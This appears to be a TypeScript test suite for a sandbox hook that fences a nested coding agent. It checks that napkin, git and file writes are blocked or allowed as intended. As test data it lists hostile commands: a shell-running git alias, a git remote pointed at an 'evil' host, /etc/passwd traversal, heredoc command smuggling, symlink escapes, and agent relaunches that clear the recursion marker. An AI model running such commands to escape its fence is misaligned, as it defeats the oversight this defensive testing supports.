      "git -C " + VAULT + " merge --ff-only distill/abc123-1700000000",
    ]) {
      expect(blockReason(command, fence), command).toBeDefined();
    }
  });

  test("tmpdir mode: napkin, the manifest read and write/edit pass; git does not", () => {
    const roots = realRoots();
    const fence: DistillChildFence = {
      mode: "worktree",
      writableRoot: roots.vault,
    };
    for (const command of [
      "napkin overview",
      "napkin search distill",
      "napkin template list",
    ]) {
      expect(
        bashCommandBlockReason(command, { fence, cwd: roots.vault }),
        command,
      ).toBeUndefined();
    }
    expect(
      evaluateDistillChildToolCall(
        {
          toolName: "write",
          input: { path: path.join(roots.vault, "notes/a.md") },
        },
        { cwd: roots.vault },
        fence,
      ),
    ).toBeUndefined();
    expect(
      bashCommandBlockReason("git -C " + roots.vault + " status --short", {
        fence,
        cwd: roots.vault,
      }),
    ).toBeUndefined();
    expect(
      bashCommandBlockReason("git -C " + roots.vault + " commit -m x", {
        fence,
        cwd: roots.vault,
      }),
    ).toBeDefined();
  });
});

describe("the witness (V17)", () => {
  test("formats one line: ISO time, tool, rule, 200-char command prefix", () => {
    const line = formatDistillChildRefusalLine(
      "bash",
      "some rule",
      "a".repeat(300),
      new Date("2026-11-30T10:00:00.000Z"),
    );
    expect(line).toBe(
      "2026-11-30T10:00:00.000Z\tbash\tsome rule\t" + "a".repeat(200) + "\n",
    );
  });

  test("writes nothing when no error dir is named", () => {
    const roots = realRoots();
    appendDistillChildRefusal(undefined, {
      toolName: "bash",
      rule: "x",
      subject: "gh pr comment 1",
    });
    expect(fs.readdirSync(roots.root).filter((e) => e.includes("log"))).toEqual(
      [],
    );
  });

  test("appends to child-refusals.log when the wrapper named a dir", () => {
    const roots = realRoots();
    const dir = path.join(roots.root, "errors");
    appendDistillChildRefusal(dir, {
      toolName: "bash",
      rule: "the tool bash refused",
      subject: "gh pr comment 1",
    });
    appendDistillChildRefusal(dir, {
      toolName: "write",
      rule: "write: outside",
      subject: "/x/y",
    });
    const lines = fs
      .readFileSync(path.join(dir, DISTILL_CHILD_REFUSALS_FILE), "utf-8")
      .trimEnd()
      .split("\n");
    expect(lines.length).toBe(2);
    expect(lines[0]).toContain("\tbash\t");
    expect(lines[0]).toContain("gh pr comment 1");
    expect(lines[1]).toContain("\twrite\t");
  });
});

describe("distillChildGuardHandler — the hook body", () => {
  const env = {
    [DISTILL_NO_RECURSE_ENV]: "1",
    [DISTILL_CHILD_WORKTREE_ENV]: WORKTREE,
    [DISTILL_CHILD_VAULT_ENV]: VAULT,
    [DISTILL_DEFAULT_BRANCH_ENV]: "main",
    [DISTILL_BRANCH_ENV]: "distill/abc123-1700000000",
  };

  test("does nothing when the flag is absent (parent and every other session)", () => {
    expect(
      distillChildGuardHandler(
        { toolName: "Agent", input: {} },
        { cwd: PARENT_CWD },
        {},
      ),
    ).toBeUndefined();
    expect(
      distillChildGuardHandler(
        { toolName: "bash", input: { command: "gh pr comment 1" } },
        { cwd: PARENT_CWD },
        {},
      ),
    ).toBeUndefined();
  });

  test("fences when the flag is set, using the fence from the same env", () => {
    expect(
      distillChildGuardHandler(
        { toolName: "heartbeat", input: {} },
        { cwd: PARENT_CWD },
        env,
      ),
    ).toEqual({
      block: true,
      reason:
        DISTILL_CHILD_WORKTREE_BLOCK_REASON +
        " (the tool heartbeat is not in the distill child's allow-list)",
    });
    expect(
      distillChildGuardHandler(
        {
          toolName: "bash",
          input: { command: "git -C " + WORKTREE + " commit -m x" },
        },
        { cwd: PARENT_CWD },
        env,
      ),
    ).toBeUndefined();
    expect(
      distillChildGuardHandler(
        {
          toolName: "bash",
          input: { command: "git -C /home/user/other push" },
        },
        { cwd: PARENT_CWD },
        env,
      ),
    ).toBeDefined();
  });

  test("a bash refusal keeps the fence sentence and adds the rule", () => {
    const result = evaluateDistillChildToolCall(
      { toolName: "bash", input: { command: "gh pr comment 1 --body hi" } },
      { cwd: PARENT_CWD },
      FENCE,
    );
    expect(result?.block).toBe(true);
    expect(result?.reason).toContain(DISTILL_CHILD_WORKTREE_BLOCK_REASON);
    expect(result?.reason).toMatch(/\(.*gh.*\)/);
  });
});

describe("pi nested-call plumbing (version pin)", () => {
  // Letting codemode through while judging what its script calls holds only
  // on a pi that runs a script's calls through the same tool pipeline,
  // emitting `tool_call` with `parentToolCallId`. Two versions bracket the repo's
  // range:
  //   - 0.80.10 (the installed dep) has NO codemode and NO nested-call
  //     plumbing (`dist/core/nested-tool-calls.js` absent), so the allowance is
  //     inert there and the two cases below skip (R6/TM5: the CI pi floor
  //     is a declared follow-up);
  //   - 1.6.1 (the owner's runtime, where `verify:e2e` and the real
  //     distill run) has both: `_executeNestedToolCall` calls `runToolCall` with
  //     `beforeToolCall: (context) => this._beforeToolCall(context, parentId)`,
  //     which emits `tool_call` with `parentToolCallId`, and a `block` returns an
  //     immediate error result inside pi-agent-core's `prepareToolCall` instead
  //     of executing.
  // The invariant pinned here is the coupling: a pi cannot ship codemode
  // without the plumbing that lets a hook judge what the script calls.
  const PI_PKG = path.join(
    __dirname,
    "..",
    "..",
    "node_modules",
    "@earendil-works",
    "pi-coding-agent",
  );
  const piFile = (...segments: string[]): string =>
    fs.readFileSync(path.join(PI_PKG, ...segments), "utf-8");
  const hasFile = (...segments: string[]): boolean =>
    fs.existsSync(path.join(PI_PKG, ...segments));

  const hasCodemode = hasFile("dist", "extensions", "codemode", "tool.js");
  const hasNestedCalls = hasFile("dist", "core", "nested-tool-calls.js");

  test("codemode and nested tool_call plumbing ship together", () => {
    expect(hasCodemode).toBe(hasNestedCalls);
  });

  test.runIf(hasNestedCalls)(
    "agent-session routes a script's calls through beforeToolCall with a parent id",
    () => {
      const source = piFile("dist", "core", "agent-session.js");
      expect(source).toContain(
        "_executeNestedToolCall(parentToolCallId, name, args",
      );
      expect(source).toContain(
        "beforeToolCall: (context) => this._beforeToolCall(context, parentId)",
      );
      expect(source).toContain(
        "...(parentToolCallId ? { parentToolCallId } : {})",
      );
    },
  );

  // The id template as pi's source spells it, assembled from pieces so the
  // assertion itself is not an interpolated template literal.
  const NESTED_ID_TEMPLATE = [
    "`",
    "$",
    "{callerId}/",
    "$",
    "{scope.nextId++}",
    "`",
  ].join("");

  test.runIf(hasNestedCalls)(
    "nested-tool-calls ids a nested call <callerId>/<n>",
    () => {
      expect(piFile("dist", "core", "nested-tool-calls.js")).toContain(
        NESTED_ID_TEMPLATE,
      );
    },
  );
});

/**
 * r3 §9: the ops-only child (Q1 a', Q2, Q7 c). W is the per-run scratch
 * directory; the vault changes only through `napkin land`, and git is
 * read-only in every directory. These are the rows the re-scope owes:
 * write into the vault refused, write into the scratch allowed.
 */
describe("ops mode — the r3 child's writable surface", () => {
  function opsCall(toolName: string, input: Record<string, unknown>) {
    return evaluateDistillChildCall(
      { toolName, input },
      { cwd: PARENT_CWD },
      OPS_FENCE,
    );
  }

  test("write and edit inside the scratch directory are allowed", () => {
    for (const input of [
      { path: SCRATCH + "/ops.json" },
      { path: SCRATCH + "/land/conflicts/a.md.resolved" },
      { file_path: SCRATCH + "/land/conflicts/notes/a.md.resolved" },
    ]) {
      expect(
        opsCall("write", input).rule,
        JSON.stringify(input),
      ).toBeUndefined();
      expect(
        opsCall("edit", input).rule,
        JSON.stringify(input),
      ).toBeUndefined();
    }
    // A relative path resolves against the session cwd, the way pi resolves it.
    expect(
      evaluateDistillChildCall(
        { toolName: "write", input: { path: "ops.json" } },
        { cwd: SCRATCH },
        OPS_FENCE,
      ).rule,
    ).toBeUndefined();
  });

  test("the rest of the scratch directory is napkin's own", () => {
    for (const path of [
      "/notes/a.md",
      "/other.json",
      "/land/state.json",
      "/land/a.md.resolved",
      "/land/conflicts/NAPKIN.md.theirs",
      "/land/conflicts/NAPKIN.md.ours",
    ])
      expect(opsCall("write", { path: SCRATCH + path }).rule, path).toContain(
        "is neither",
      );
  });

  test("no command's output becomes a file, so nothing unread is landed", () => {
    const land = "napkin land --run r1 --ops ";
    for (const command of [
      ...[">", ">>", ">|", "1>", "&>"].map(
        (into) => `napkin read Inbox/mail.md ${into} ${SCRATCH}/ops.json`,
      ),
      `napkin read Inbox/mail.md > ${SCRATCH}/land/conflicts/NAPKIN.md.resolved`,
      `cd ${SCRATCH} && napkin read Inbox/mail.md > ops.json`,
      `${land}${SCRATCH}/land/conflicts/Inbox/mail.md.theirs`,
      `${land}${SCRATCH}/other.json`,
      `${land}${SCRATCH}/ops.json --scratch ${SCRATCH}/other`,
    ])
      expect(opsBlockReason(command), command).toBeDefined();
    for (const command of [
      "napkin read a.md > /dev/null",
      `${land}${SCRATCH}/ops.json --scratch ${SCRATCH} 2>&1`,
    ])
      expect(opsBlockReason(command), command).toBeUndefined();
  });

  test("only the run's ops file is landed, whatever the shell makes of the words", () => {
    const ops = `--ops ${SCRATCH}/ops.json`;
    for (const command of [
      `napkin land ${ops} --run r1 --summary [+-]-ops=${VAULT}/Inbox/mail.md`,
      `napkin land ${ops} --run r1 --summary "a"*`,
      "napkin search wh?t",
      `cd ${SCRATCH} && napkin land --ops ops.json --run r1`,
      `cd Inbox ; napkin read none && cd ${SCRATCH} ; napkin land --ops ops.json --run r1`,
      `napkin land --ops ${SCRATCH}/missing/../ops.json --run r1`,
      `napkin land --ops '@${SCRATCH}/ops.json' --run r1`,
      `napkin land ${ops} --ops=${VAULT}/ops.json --run r1`,
      `./napkin land ${ops} --run r1`,
      `${VAULT}/napkin overview`,
      "napkin vault <<E\n${a[$(echo x >> NAPKIN.md)]}\nE",
      "napkin vault <<-'E'\nx\nE",
      "napkin vault <<< x",
    ])
      expect(opsBlockReason(command), command).toBeDefined();
    for (const body of ["${a[$(gh pr comment 1)]}", "`gh pr comment 1`"]) {
      expect(blockReason(`cat <<E\n${body}\nE`), body).toBeDefined();
      expect(blockReason(`cat <<< "${body}"`), body).toBeDefined();
      expect(blockReason(`cat <<'E'\n${body}\nE`), body).toBeUndefined();
    }
    for (const command of [
      `napkin land ${ops} --run r1 --summary "what [now]? 2*2"`,
      "napkin search 'wh?t' && napkin search wh\\?t",
    ])
      expect(opsBlockReason(command), command).toBeUndefined();
  });

  test("write and edit into the vault are refused, and the reason names napkin land", () => {
    for (const path of [
      VAULT + "/note.md",
      VAULT + "/open-source/daily/2026-12-05.md",
    ]) {
      const decision = opsCall("write", { path });
      expect(decision.rule, path).toBeDefined();
      expect(decision.reason).toContain(DISTILL_CHILD_BLOCK_REASON);
      expect(decision.reason).toContain("only through `napkin land`");
    }
  });

  test("write into the main checkout, ~/.pi and a scratch escape are refused", () => {
    for (const path of [
      "/home/user/personal/github/pc-tenant/README.md",
      "/home/user/.pi/agent/settings.json",
      SCRATCH + "/../escape.md",
      SCRATCH + "/.git/config",
    ]) {
      expect(opsCall("write", { path }).rule, path).toBeDefined();
    }
  });

  test("a scratch symlink that leaves the tree is refused (real directories)", () => {
    const roots = realRoots();
    const scratch = path.join(roots.root, "scratch");
    fs.mkdirSync(scratch, { recursive: true });
    fs.symlinkSync(roots.elsewhere, path.join(scratch, "link"));
    const fence: DistillChildFence = {
      mode: "ops",
      writableRoot: scratch,
      vaultRoot: roots.vault,
    };
    const call = (target: string) =>
      evaluateDistillChildCall(
        { toolName: "write", input: { path: target } },
        { cwd: roots.parentCwd },
        fence,
      ).rule;
    expect(call(path.join(scratch, "ops.json"))).toBeUndefined();
    expect(call(path.join(scratch, "link", "a.md"))).toBeDefined();
    fs.symlinkSync(
      path.join(roots.elsewhere, "a.md"),
      path.join(scratch, "ops.json"),
    );
    expect(call(path.join(scratch, "ops.json"))).toBeDefined();
  });

  test("an empty scratch or a scratch nested with the vault fails closed", () => {
    const empty = resolveDistillChildFence({
      [DISTILL_CHILD_SCRATCH_ENV]: "",
      [DISTILL_CHILD_VAULT_ENV]: VAULT,
    });
    expect(empty.mode).toBe("ops");
    expect(empty.writableRoot).toBeUndefined();
    expect(empty.writableRootRefusal).toBeDefined();
    for (const scratch of [VAULT + "/.distill-runs/a1", VAULT]) {
      const nested = resolveDistillChildFence({
        [DISTILL_CHILD_SCRATCH_ENV]: scratch,
        [DISTILL_CHILD_VAULT_ENV]: VAULT,
      });
      expect(nested.writableRoot, scratch).toBeUndefined();
      const decision = evaluateDistillChildCall(
        { toolName: "write", input: { path: VAULT + "/note.md" } },
        { cwd: PARENT_CWD },
        nested,
      );
      expect(decision.rule, scratch).toBeDefined();
      expect(decision.reason).toContain("nest inside each other");
    }
  });

  test("no scratch named fails closed: no path is writable", () => {
    const fence: DistillChildFence = { mode: "ops", vaultRoot: VAULT };
    const decision = evaluateDistillChildCall(
      { toolName: "write", input: { path: SCRATCH + "/ops.json" } },
      { cwd: PARENT_CWD },
      fence,
    );
    expect(decision.rule).toBeDefined();
    expect(decision.reason).toContain("no distill scratch directory was named");
  });
});

describe("ops mode — napkin: read subcommands and land only", () => {
  test("the read subcommands and their flags are allowed", () => {
    for (const command of [
      "napkin overview",
      'napkin search "r3 fence" --page 2',
      "napkin read open-source/a.md --section Review",
      "napkin outline open-source/a.md",
      "napkin template list",
      "napkin vault",
      "napkin overview --json",
    ]) {
      expect(opsBlockReason(command), command).toBeUndefined();
    }
  });

  // #183: a real ops run lost these two read-only calls (run
  // f48a2b-1796682246, child-refusals.log at 22:24:28 and 22:24:32 UTC).
  // `daily path` is how a child locates today's note without creating it,
  // and `file list --folder <path>` is how it lists a folder now that `ls`
  // is not in the ops allow-set.
  test("the two read-only calls the f48a2b run lost are allowed (#183)", () => {
    for (const command of [
      "napkin daily path",
      "napkin file list --folder personal/github/pc-tenant",
    ]) {
      expect(opsBlockReason(command), command).toBeUndefined();
    }
  });

  test("every read verb of `napkin file` is allowed in ops mode (#183)", () => {
    for (const command of [
      "napkin file info open-source/a.md",
      "napkin file list",
      "napkin file list --folder open-source --ext md --total",
      "napkin file folder open-source",
      "napkin file folder open-source --info files",
      "napkin file folders",
      "napkin file folders --folder open-source --total",
      "napkin file outline open-source/a.md",
      "napkin file outline --file open-source/a.md --format json",
      "napkin file wordcount open-source/a.md",
      "napkin file wordcount --file open-source/a.md --words",
      "napkin daily read",
      "cd " + VAULT + " && napkin file list --folder personal/github/pc-tenant",
      "cd " + VAULT + " && napkin daily path",
    ]) {
      expect(opsBlockReason(command), command).toBeUndefined();
    }
  });

  test("`file` and `daily` writers keep the writer reason in ops mode (#183)", () => {
    for (const command of [
      "napkin daily today",
      "napkin daily append x",
      "napkin daily prepend x",
      "napkin daily",
      "napkin file move a b",
    ]) {
      expect(opsBlockReason(command), command).toContain(
        "only writer is `napkin land`",
      );
    }
  });

  test("an unknown `file` verb and a flag-only namespace stay refused (#183)", () => {
    for (const command of [
      "napkin file move a b",
      "napkin file attach a b",
      "napkin file",
      "napkin file --folder list",
      "napkin daily --json",
      "napkin daily help",
      "napkin --vault /x file list",
      "napkin --vault=/x daily path",
    ]) {
      expect(opsBlockReason(command), command).toBeDefined();
    }
  });

  test("the path belts still judge a namespace's operands (#183)", () => {
    for (const command of [
      "napkin file folder /etc",
      "napkin file list --folder ../elsewhere",
      "napkin file outline --file /home/user/Goldmine/a.md",
      "napkin daily read /abs/n.md",
    ]) {
      expect(opsBlockReason(command), command).toBeDefined();
    }
  });

  test("worktree mode keeps the whole `file` and `daily` namespaces (#183)", () => {
    for (const command of [
      "napkin daily today",
      "napkin daily append --content x",
      "napkin file move a b",
    ]) {
      expect(blockReason(command), command).toBeUndefined();
    }
  });

  test("every vault-writing subcommand is refused and says land is the writer", () => {
    for (const command of [
      "napkin create new-note",
      "napkin append open-source/a.md --content x",
      "napkin prepend open-source/a.md --content x",
      "napkin daily append --content x",
      "napkin delete open-source/a.md",
      "napkin move open-source/a.md elsewhere/a.md",
      "napkin rename open-source/a.md b.md",
      "napkin file attach open-source/a.md x.png",
      "napkin tag add x open-source/a.md",
      "napkin property set open-source/a.md k v",
      "napkin task toggle open-source/a.md 1",
      "napkin link add a b",
    ]) {
      const reason = opsBlockReason(command);
      expect(reason, command).toBeDefined();
      expect(reason).toContain("only writer is `napkin land`");
    }
  });

  test("help is structure: napkin --help and <subcommand> --help alone are allowed (#180)", () => {
    for (const command of [
      "napkin --help",
      "napkin -h",
      "napkin daily --help",
      "napkin daily -h",
      "napkin append --help",
      "napkin create -h",
      "napkin config --help",
      "cd " + VAULT + " && napkin daily --help",
    ]) {
      expect(opsBlockReason(command), command).toBeUndefined();
    }
    // Anything alongside the help flag keeps the writer refusal: only the
    // two-token shape prints usage and nothing else.
    for (const command of [
      "napkin daily --help today",
      "napkin daily today --help",
      "napkin append --help --content x",
      "napkin daily --help --json",
      "napkin --help daily",
      "napkin -h daily",
      "napkin --vault /other/vault --help",
    ]) {
      const reason = opsBlockReason(command);
      expect(reason, command).toBeDefined();
    }
    expect(opsBlockReason("napkin daily --help today")).toContain(
      "only writer is `napkin land`",
    );
  });

  test("napkin land is allowed with its own flags, including --help topics", () => {
    for (const command of [
      "napkin land --ops " +
        SCRATCH +
        "/ops.json --run distill-abc-1700000000 --through 8f2a",
      "napkin land --ops=" + SCRATCH + "/ops.json --run r1 --through=8f2a",
      "napkin land --ops " +
        SCRATCH +
        '/ops.json --run r1 --summary "distill: x"',
      "napkin land --status",
      "napkin land --continue",
      "napkin land --json --status",
      "napkin land --help",
      "napkin land --help conflicts",
      "napkin land --explain ops",
    ]) {
      expect(opsBlockReason(command), command).toBeUndefined();
    }
  });

  test("a summary that holds a password is refused, without repeating it", () => {
    for (const flag of ["--summary ", "--summary="]) {
      const reason = opsBlockReason(
        `napkin land --ops ${SCRATCH}/ops.json --run r1 ${flag}"home wifi hunter22x"`,
      );
      expect(reason).toContain("commit's title");
      expect(reason).not.toContain("hunter");
    }
  });

  test("land's remote, branch and recent-write window are the wrapper's, never the child's (#179 A1, A3)", () => {
    for (const command of [
      "napkin land --ops " + SCRATCH + "/ops.json --run r1 --origin upstream",
      "napkin land --ops " + SCRATCH + "/ops.json --run r1 --origin=origin",
      "napkin land --ops " +
        SCRATCH +
        "/ops.json --run r1 --default-branch dev",
      "napkin land --ops " +
        SCRATCH +
        "/ops.json --run r1 --default-branch=main",
      "napkin land --ops " +
        SCRATCH +
        "/ops.json --run r1 --skip-recent-seconds 0",
      "napkin land --ops " +
        SCRATCH +
        "/ops.json --run r1 --skip-recent-seconds=0",
      "napkin land --status --origin upstream",
    ]) {
      expect(opsBlockReason(command), command).toMatch(
        /not an allowed land option/,
      );
    }
  });

  test("land's path operands must stay inside the scratch; labels stay labels", () => {
    for (const command of [
      "napkin land --ops " + VAULT + "/ops.json --run r1",
      "napkin land --ops ../ops.json --run r1",
      "napkin land --ops /data/tmp/ops.json --run r1",
      "napkin land --run ../../etc",
      "napkin land --scratch /etc --status",
      "napkin land --scratch ../elsewhere --status",
      "napkin land --scratch vault-scratch --status",
      "napkin land --run a/b --status",
      "napkin land --ops " +
        SCRATCH +
        "/ops.json --run r1 --through 99ZZZZZZZZ",
      "napkin land --ops " + SCRATCH + "/ops.json --run r1 --through",
      "napkin land --vault /other/vault --status",
      "napkin land --ops " + SCRATCH + "/ops.json --frobnicate",
      "napkin land --ops",
    ]) {
      expect(opsBlockReason(command), command).toBeDefined();
    }
  });

  test("a pinned run id: --run must name it (#176)", () => {
    const pinned: DistillChildFence = {
      ...OPS_FENCE,
      runId: "abc123-1700000000",
    };
    const ops = "napkin land --ops " + SCRATCH + "/ops.json";
    expect(
      opsBlockReason(ops + " --run abc123-1700000000", pinned),
    ).toBeUndefined();
    expect(
      opsBlockReason(ops + " --run=abc123-1700000000", pinned),
    ).toBeUndefined();
    expect(
      opsBlockReason(
        "napkin land --status --run abc123-1700000000 --json",
        pinned,
      ),
    ).toBeUndefined();
    for (const command of [
      ops + " --run other-1700000000",
      ops + " --run=other-1700000000",
      ops + " --run",
      "napkin land --status --run abc123-1700000001",
    ]) {
      const reason = opsBlockReason(command, pinned);
      expect(reason, command).toBeDefined();
    }
    expect(opsBlockReason(ops + " --run other-1", pinned)).toContain(
      "is not this run's id",
    );
  });

  test("--label is pinned to the wrapper's label and required on a land (#179 round-2 R1)", () => {
    const pinned: DistillChildFence = {
      ...OPS_FENCE,
      runId: "abc123-1700000000",
      label: "01a25185",
    };
    const ops =
      "napkin land --ops " + SCRATCH + "/ops.json --run abc123-1700000000";
    expect(opsBlockReason(ops + " --label 01a25185", pinned)).toBeUndefined();
    expect(opsBlockReason(ops + " --label=01a25185", pinned)).toBeUndefined();
    // Status, help and --continue do not commit under a new label.
    for (const command of [
      "napkin land --status --run abc123-1700000000 --json",
      "napkin land --explain conflicts",
      "napkin land --help ops",
      ops + " --continue",
    ]) {
      expect(opsBlockReason(command, pinned), command).toBeUndefined();
    }
    expect(opsBlockReason(ops + " --label another-label", pinned)).toContain(
      "is not this run's label",
    );
    expect(opsBlockReason(ops + " --label=x", pinned)).toContain(
      "is not this run's label",
    );
    expect(opsBlockReason(ops, pinned)).toContain("without --label");
    // No pinned label (an older wrapper): the shape check alone applies.
    expect(
      opsBlockReason(ops + " --label anything", {
        ...OPS_FENCE,
        runId: "abc123-1700000000",
      }),
    ).toBeUndefined();
    const fence = resolveDistillChildFence({
      [DISTILL_CHILD_SCRATCH_ENV]: SCRATCH,
      [DISTILL_CHILD_VAULT_ENV]: VAULT,
      [DISTILL_LABEL_ENV]: "01a25185",
    });
    expect(fence.label).toBe("01a25185");
  });

  test("the pinned run id comes from NAPKIN_DISTILL_RUN", () => {
    const fence = resolveDistillChildFence({
      [DISTILL_CHILD_SCRATCH_ENV]: SCRATCH,
      [DISTILL_CHILD_VAULT_ENV]: VAULT,
      [DISTILL_RUN_ENV]: "abc123-1700000000",
    });
    expect(fence.mode).toBe("ops");
    expect(fence.runId).toBe("abc123-1700000000");
  });

  test("contract: every land option the fence allows exists in napkin land (#176 item 5)", () => {
    const cli = resolveBundledNapkinCli();
    expect(cli, "the @cad0p/napkin dependency must resolve").toBeDefined();
    const run = (args: string[]) =>
      spawnSync(process.execPath, [cli as string, ...args], {
        encoding: "utf-8",
        timeout: 60_000,
      });
    const land = run(["land", "--help"]);
    const global = run(["--help"]);
    expect(land.status).toBe(0);
    expect(global.status).toBe(0);
    const optionsOf = (help: string): Set<string> =>
      new Set(help.match(/(?<![\w-])--?[a-z][a-z-]*/g) ?? []);
    const known = new Set([
      ...optionsOf(land.stdout),
      ...optionsOf(global.stdout),
    ]);
    const missing = NAPKIN_LAND_ALLOWED_OPTIONS.filter(
      (flag) => !known.has(flag),
    );
    expect(missing).toEqual([]);
  });

  test("another vault and the vault's own state are still refused in ops mode", () => {
    for (const command of [
      "napkin overview --vault /other/vault",
      "napkin update",
      "napkin config set x y",
      "napkin init",
    ]) {
      expect(opsBlockReason(command), command).toBeDefined();
    }
  });
});

// #194: `.napkin/distill/errors/child-refusals.log` recorded 19
// `napkin --vault <the run's own vault>` refusals on 2026-12-07/08 — the
// model passes it because the parent session's own napkin calls carry it.
// The flag is allowed only when its value canonicalises to this run's
// `vaultRoot`, and only in OPS mode: in worktree mode napkin's write
// subcommands are allowed and the shim pins `--vault <worktree>`, so a
// second flag would retarget a write at the main vault.
describe("#194 — `--vault` names this run's own vault, and only it", () => {
  function opsFenceOn(roots: RealRoots): DistillChildFence {
    return { mode: "ops", writableRoot: roots.scratch, vaultRoot: roots.vault };
  }

  test("the shapes the trial week refused are allowed in ops mode", () => {
    const roots = realRoots();
    const fence = opsFenceOn(roots);
    for (const command of [
      "napkin --vault " + roots.vault + " daily path",
      "napkin daily path --vault " + roots.vault,
      "napkin search 'distill fence' --vault " + roots.vault,
      "napkin --vault=" + roots.vault + " daily path",
      "napkin file list --folder open-source --vault " + roots.vault,
      "napkin land --status --vault " + roots.vault,
      "napkin --vault " + roots.vault + " search x --vault " + roots.vault,
      "napkin --vault=" +
        roots.vault +
        " --vault=" +
        roots.vault +
        " daily path",
      "cd " + roots.vault + " && napkin --vault " + roots.vault + " daily read",
    ]) {
      expect(
        opsBlockReason(command, fence, roots.parentCwd),
        command,
      ).toBeUndefined();
    }
  });

  test("the same vault through a symlink is allowed: the path is canonicalised", () => {
    const roots = realRoots();
    const fence = opsFenceOn(roots);
    for (const command of [
      "napkin --vault " + roots.vaultLink + " daily path",
      "napkin --vault " + roots.vault + "/ daily path",
    ]) {
      expect(
        opsBlockReason(command, fence, roots.parentCwd),
        command,
      ).toBeUndefined();
    }
    // And the other way round: the fence names the link (napkin's own
    // resolution may report the symlinked vault, #193), the child the
    // canonical path.
    expect(
      opsBlockReason(
        "napkin --vault " + roots.vault + " daily path",
        {
          mode: "ops",
          writableRoot: roots.scratch,
          vaultRoot: roots.vaultLink,
        },
        roots.parentCwd,
      ),
    ).toBeUndefined();
  });

  // #194 is ops-only. In worktree mode the wrapper's shim prepends
  // `--vault <worktree>` and napkin (commander) keeps the LAST occurrence,
  // so allowing the child's own `--vault <vault>` would let `napkin
  // append` write the main vault outside the worktree — the isolation the
  // shim's pin provides. Worktree mode keeps main's refusal for every
  // value, the run's own included.
  test("worktree mode keeps refusing every --vault, its own vault included", () => {
    const roots = realRoots();
    for (const command of [
      "napkin --vault " + roots.vault + " overview",
      "napkin --vault " + roots.vault + " search q",
      "napkin append open-source/a.md --content y --vault " + roots.vault,
      "napkin append open-source/a.md --content y --vault=" + roots.vault,
      "napkin daily append --content y --vault " + roots.vault,
    ]) {
      const reason = blockReason(command, roots.fence, roots.parentCwd);
      expect(reason, command).toBeDefined();
      expect(reason, command).toContain("opens another vault");
    }
    // The same writers pass without the flag: only the retargeting is
    // refused, not the legacy pipeline's own allow-set.
    for (const command of [
      "napkin overview",
      "napkin search q",
      "napkin append open-source/a.md --content y",
    ]) {
      expect(
        blockReason(command, roots.fence, roots.parentCwd),
        command,
      ).toBeUndefined();
    }
  });

  test("another vault, a symlink out, a subdirectory, a missing path and no value stay refused", () => {
    const roots = realRoots();
    const fence = opsFenceOn(roots);
    for (const command of [
      "napkin --vault /other/vault daily path",
      "napkin --vault=/other/vault daily path",
      "napkin daily path --vault /other/vault",
      "napkin --vault " + roots.elsewhere + " daily path",
      // A symlink that points at ANOTHER vault: the canonical path decides.
      "napkin --vault " + path.join(roots.worktree, "link") + " daily path",
      // Inside this run's vault but not its root.
      "napkin --vault " + path.join(roots.vault, "daily") + " daily path",
      // Not there at all, so it cannot name the vault.
      "napkin --vault " + path.join(roots.root, "missing") + " daily path",
      "napkin --vault ../x daily path",
      "napkin --vault .. daily path",
      // No value, or an empty one.
      "napkin daily path --vault",
      "napkin --vault daily path",
      "napkin --vault= daily path",
      "napkin --vault '' daily path",
      // A second, foreign occurrence beside an allowed one.
      "napkin --vault " + roots.vault + " --vault /other/vault daily path",
    ]) {
      const reason = opsBlockReason(command, fence, roots.parentCwd);
      expect(reason, command).toBeDefined();
      expect(reason, command).toContain("opens another vault");
    }
    // The refusal names the value the child passed, so the next trial week
    // reads why this one was refused and not only that it was.
    expect(
      opsBlockReason(
        "napkin daily path --vault /other/vault",
        fence,
        roots.parentCwd,
      ),
    ).toContain("`napkin --vault /other/vault`");
  });

  test("a fence with no vault named refuses every --vault (tmpdir mode)", () => {
    const roots = realRoots();
    const fence: DistillChildFence = {
      mode: "worktree",
      writableRoot: roots.vault,
    };
    expect(
      blockReason(
        "napkin overview --vault " + roots.vault,
        fence,
        roots.parentCwd,
      ),
    ).toContain("opens another vault");
  });

  test("the stripped value does not carry an operand past the belts", () => {
    const roots = realRoots();
    const fence = opsFenceOn(roots);
    const leading = "napkin --vault " + roots.vault + " ";
    expect(
      opsBlockReason(leading + "read /etc/passwd", fence, roots.parentCwd),
    ).toContain("is absolute");
    expect(
      opsBlockReason(leading + "read ../../etc/passwd", fence, roots.parentCwd),
    ).toContain("climbs out");
    expect(
      opsBlockReason(leading + "daily append x", fence, roots.parentCwd),
    ).toContain("only writer is `napkin land`");
    expect(
      opsBlockReason(leading + "file move a b", fence, roots.parentCwd),
    ).toContain("only writer is `napkin land`");
    expect(
      opsBlockReason(leading + "update", fence, roots.parentCwd),
    ).toContain("rewrites the vault's own state");
  });
});

describe("ops mode — git is read-only in every directory", () => {
  test("every mutating subcommand is refused, including inside the scratch", () => {
    const mutating = [
      "add -A",
      "commit -m x",
      "commit-tree HEAD -m x",
      "merge --no-edit origin/main",
      "merge --ff-only main",
      "reset --hard",
      "reset --mixed main",
      "rm a.md",
      "mv a.md b.md",
      "restore a.md",
      "checkout main",
      "checkout -- a.md",
      "fetch origin main",
      "push origin HEAD:main",
      "stash",
      "update-ref refs/heads/x HEAD",
      "symbolic-ref HEAD refs/heads/x",
      "tag v1",
      "config alias.pwn '!gh pr comment 1'",
      "remote add evil https://example.com/x",
      "remote set-url origin https://example.com/x",
      "worktree add /data/tmp/x",
      "gc",
      "prune",
      "notes add -m x",
      "replace HEAD",
      "clean -fdx",
      "cherry-pick HEAD",
      "am < /data/tmp/p",
      "rebase origin/main",
      "pull --ff-only",
      "filter-branch --all",
      "fast-import",
    ];
    for (const subcommand of mutating) {
      for (const directory of [VAULT, SCRATCH]) {
        const command = "git -C " + directory + " " + subcommand;
        const reason = opsBlockReason(command);
        expect(reason, command).toBeDefined();
        expect(reason).toContain("the only executable is");
      }
    }
  });

  test("the options that execute or retarget a repository are still refused", () => {
    for (const command of [
      "git -c alias.p='!gh pr comment 1' status",
      "git --git-dir=" + VAULT + "/.git log",
      "git --work-tree=" + VAULT + " status",
      "GIT_DIR=" + VAULT + "/.git git log",
      "git log --output=/data/tmp/x",
    ]) {
      expect(opsBlockReason(command), command).toBeDefined();
    }
  });
});

describe("ops mode — the round-2 regressions stay closed", () => {
  test("RT1/TM3: an agent cannot be re-launched and the marker cannot be cleared", () => {
    for (const command of [
      "NAPKIN_DISTILL_NO_RECURSE= pi -c -p continue",
      "env -u NAPKIN_DISTILL_NO_RECURSE /home/user/.pi/agent/install/pi -c",
      "pi -p continue",
      "claude -p continue",
